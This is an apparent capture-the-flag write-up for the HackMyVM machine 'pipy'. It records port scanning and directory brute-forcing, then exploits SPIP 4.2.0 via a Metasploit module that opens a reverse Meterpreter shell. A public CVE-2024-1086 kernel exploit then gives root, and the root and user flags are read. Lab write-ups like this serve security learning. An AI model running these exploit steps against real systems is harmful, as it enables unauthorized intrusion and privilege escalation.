---
date: 2025-05-22T22:11:12+08:00
title : 'HackMyVM-pipy'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap -p- 192.168.31.238 --min-rate 5000
Starting Nmap 7.95 ( https://nmap.org ) at 2025-05-22 10:11 EDT
Nmap scan report for pipy (192.168.31.238)
Host is up (0.0011s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
MAC Address: 08:00:27:70:21:77 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)

Nmap done: 1 IP address (1 host up) scanned in 3.07 seconds

$ feroxbuster -u 'http://192.168.31.238/' -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-lowercase-2.3-medium.txt --random-agent -x php,html,txt,zip -C 404,502

403      GET        9l       28w      279c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
404      GET        9l       31w      276c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
200      GET      140l      202w     1497c http://192.168.31.238/squelettes-dist/css/reset.css
200      GET      256l      892w     8312c http://192.168.31.238/plugins-dist/mediabox/javascript/spip.mediabox.js
200      GET      880l     3034w    28519c http://192.168.31.238/plugins-dist/porte_plume/javascript/jquery.markitup_pour_spip.js
200      GET       25l       38w     1297c http://192.168.31.238/local/cache-css/clear-urlabs-a1fc-urlabs-a1fc-minify-a64c.css
200      GET       59l      166w     5467c http://192.168.31.238/local/cache-css/cssdyn-css_barre_outils_icones_css-e04088da.css
200      GET      198l      469w     5967c http://192.168.31.238/local/cache-css/minipage-urlabs-7246-urlabs-7246.css
200      GET      126l      461w     7518c http://192.168.31.238/spip.php
200      GET      371l     1466w    13292c http://192.168.31.238/local/cache-css/spip_admin-f-4398fa35.css
200      GET       74l      259w     2100c http://192.168.31.238/local/cache-css/clear-urlabs-a1fc-urlabs-a1fc.css
200      GET      170l      335w     3276c http://192.168.31.238/local/cache-css/bigup-f-982cb77b.css
200      GET       25l       73w     5088c http://192.168.31.238/local/cache-css/minipage-urlabs-7246-urlabs-7246-minify-7459.css.last
200      GET      234l      450w     4285c http://192.168.31.238/local/cache-css/dropdown-f-fa22ac86.css
200      GET       40l      114w     3192c http://192.168.31.238/local/cache-css/minipres-urlabs-7b4b-urlabs-7b4b-minify-4eeb.css.last
200      GET      206l      419w     4438c http://192.168.31.238/local/cache-css/lity.mediabox-f-110af553.css
200      GET      163l      316w     2849c http://192.168.31.238/local/cache-css/lity-f-8a5d4cf0.css
200      GET       59l      166w     5434c http://192.168.31.238/local/cache-css/cssdyn-css_barre_outils_icones_css-d8e4a98e-f-cb0fc103.css
200      GET     2284l     8153w   265121c http://192.168.31.238/local/cache-css/f55e08b75092d932036424154abee4b6.css
200      GET      126l      461w     7519c http://192.168.31.238/index.php
301      GET        9l       28w      316c http://192.168.31.238/local => http://192.168.31.238/local/
200      GET      705l     1688w    22638c http://192.168.31.238/local/cache-js/jsdyn-javascript_porte_plume_start_js-21881fd6.js
200      GET       22l       73w      748c http://192.168.31.238/plugins-dist/mediabox/javascript/splash.mediabox.js
301      GET        9l       28w      321c http://192.168.31.238/javascript => http://192.168.31.238/javascript/
200      GET      206l      419w     4438c http://192.168.31.238/plugins-dist/mediabox/lity/css/lity.mediabox.css
200      GET       48l      125w     1144c http://192.168.31.238/local/cache-js/jsdyn-javascript_bigup_trads_js-fc98c14f.js
200      GET      705l     1655w    22337c http://192.168.31.238/local/cache-js/jsdyn-javascript_porte_plume_start_js-1dccaf0f.js.last
200      GET       48l      125w     1144c http://192.168.31.238/local/cache-js/jsdyn-javascript_bigup_trads_js-fc98c14f.js.last
200      GET       53l      118w     2233c http://192.168.31.238/squelettes-dist/forum.html
200      GET       26l       46w     1414c http://192.168.31.238/squelettes-dist/rss_forum_thread.html
200      GET       85l      202w     3092c http://192.168.31.238/squelettes-dist/breve.html
200      GET    10993l    45090w   293671c http://192.168.31.238/prive/javascript/jquery.js
...
```

![截图 1](assets/001.png)

![截图 2](assets/002.png)

```text
$ searchsploit spip 4.2
SPIP v4.2.0 - Remote Code Execution (Unauthenticated)                                                                       | php/webapps/51536.py
```

这个脚本不是很好用

```text
$ head -n 10 51536.py
#!/usr/bin/env python3
# -*- coding: utf-8 -*-

# Exploit Title: SPIP v4.2.1 - Remote Code Execution (Unauthenticated)
# Google Dork: inurl:"/spip.php?page=login"
# Date: 19/06/2023
# Exploit Author: nuts7 (https://github.com/nuts7/CVE-2023-27372)
# Vendor Homepage: https://www.spip.net/
# Software Link: https://files.spip.net/spip/archives/
# Version: < 4.2.1 (Except few fixed versions indicated in the description)

msf6 > search CVE-2023-27372

Matching Modules
================

   #  Name                                   Disclosure Date  Rank       Check  Description
   -  ----                                   ---------------  ----       -----  -----------
   0  exploit/multi/http/spip_rce_form       2023-02-27       excellent  Yes    SPIP form PHP Injection
   1    \_ target: PHP In-Memory             .                .          .      .
   2    \_ target: Unix/Linux Command Shell  .                .          .      .
   3    \_ target: Windows Command Shell     .                .          .      .


Interact with a module by name or index. For example info 3, use 3 or use exploit/multi/http/spip_rce_form
After interacting with a module you can manually set a TARGET with set TARGET 'Windows Command Shell'

msf6 exploit(multi/http/spip_rce_form) > exploit

[*] Started reverse TCP handler on 192.168.31.187:4444
[*] Running automatic check ("set AutoCheck false" to disable)
[*] SPIP Version detected: 4.2.0
[+] The target appears to be vulnerable. The detected SPIP version (4.2.0) is vulnerable.
[*] Got anti-csrf token: iYe2q77AjJpzr7DiCN466DffCNPeUp0xMFqKM8HZ2jA5IWNjp6Vhzoioj1CV4d/wM8wzPYKIJAYCiLEY+fBNfgPHcNshG3+b
[*] 192.168.31.238:80 - Attempting to exploit...
[*] Sending stage (40004 bytes) to 192.168.31.238
[*] Meterpreter session 1 opened (192.168.31.187:4444 -> 192.168.31.238:41532) at 2025-05-22 10:27:32 -0400

meterpreter > shell -t
[*] env TERM=xterm HISTFILE= /usr/bin/script -qc /bin/bash /dev/null
Process 3099 created.
Channel 0 created.
www-data@pipy:/var/www/html$

(remote) www-data@pipy:/var/www/html$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data

(remote) www-data@pipy:/tmp$ uname -a
Linux pipy 5.15.0-84-generic #93-Ubuntu SMP Tue Sep 5 17:16:10 UTC 2023 x86_64 x86_64 x86_64 GNU/Linux

https://github.com/Notselwyn/CVE-2024-1086
working on most Linux kernels between v5.14 and v6.6, including Debian, Ubuntu, and KernelCTF.
```

用人家已经编译好的

```text
www-data@pipy:/var/www/html$ ./exploit
[*] creating user namespace (CLONE_NEWUSER)...
[*] creating network namespace (CLONE_NEWNET)...
[*] setting up UID namespace...
[*] configuring localhost in namespace...
[*] setting up nftables...
[+] running normal privesc
[*] waiting for the calm before the storm...
[*] sending double free buffer packet...
[*] spraying 16000 pte's...
[*] checking 16000 sprayed pte's for overlap...
[+] confirmed double alloc PMD/PTE
[+] found possible physical kernel base: 000000007ba00000
[+] verified modprobe_path/usermodehelper_path: 000000007d88c0a0 ('/sanitycheck')...
[*] overwriting path with PIDs in range 0->65536...
/bin/sh: 0: can't access tty; job control turned off
# id
uid=0(root) gid=0(root) groups=0(root)

# cat /root/root.txt
ab55ed08716cd894e8097a87dafed016

# ls -la /home
total 12
drwxr-xr-x  3 root   root   4096 Oct  4  2023 .
drwxr-xr-x 19 root   root   4096 Oct  2  2023 ..
drwxr-x---  6 angela angela 4096 Oct 17  2023 angela

# cat /home/angela/user.txt
dab37650d43787424362d5805140538d
```
